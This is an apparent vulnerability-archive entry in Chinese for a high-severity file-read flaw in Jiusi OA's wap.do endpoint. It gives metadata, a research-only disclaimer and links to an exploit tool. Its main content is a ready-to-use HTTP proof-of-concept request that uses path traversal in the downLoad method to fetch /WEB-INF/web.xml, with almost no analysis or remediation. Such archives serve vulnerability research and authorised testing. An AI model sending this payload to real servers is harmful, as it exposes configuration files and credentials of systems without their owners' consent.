---
title: 九思 OA wap.do 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 九思
product: 九思OA
published: '2023-10-23'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/1475436f-6628-47dc-9a26-ec51ae988269
biupoc_url: https://poc.biu.life/ti/onQe-eiXcGOFkSyyEZAuMZyVkn37Fg-8EIbxPNlILq7O_RkfhxaFjulSt_PJ_2n5P92B1lZbRqbosMe2c_w
references:
- https://www.ddpoc.com/DVB-2022-3969.html
- https://cn-sec.com/archives/2255039.html
- https://github.com/szjr123/JiusiOAExploitTool
- https://cn-sec.com/archives/4964726.html
---

# 九思 OA wap.do 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/onQe-eiXcGOFkSyyEZAuMZyVkn37Fg-8EIbxPNlILq7O_RkfhxaFjulSt_PJ_2n5P92B1lZbRqbosMe2c_w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：九思OA
- **收录日期**：2023-10-23
- **PoC 状态**：Public

## 描述

九思 OA wap.do 文件读取漏洞

## PoC

```http
POST /jsoa/wap.do?method=downLoad HTTP/1.1
Host: 
Accept: */*
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (iPad; CPU iPad OS 14_2 like Mac OS X) AppleWebKit/536.0 (KHTML, like Gecko) FxiOS/17.4o2500.0 Mobile/82F555 Safari/536.0

path=..%2F&name=&FileName=%2FWEB-INF%2Fweb.xml
```

独立文件：[`pocs/2023/2023_九思-oa-wap-do-文件读取漏洞.http`](../../pocs/2023/2023_九思-oa-wap-do-文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/1475436f-6628-47dc-9a26-ec51ae988269
- https://www.ddpoc.com/DVB-2022-3969.html
- https://cn-sec.com/archives/2255039.html
- https://github.com/szjr123/JiusiOAExploitTool
- https://cn-sec.com/archives/4964726.html
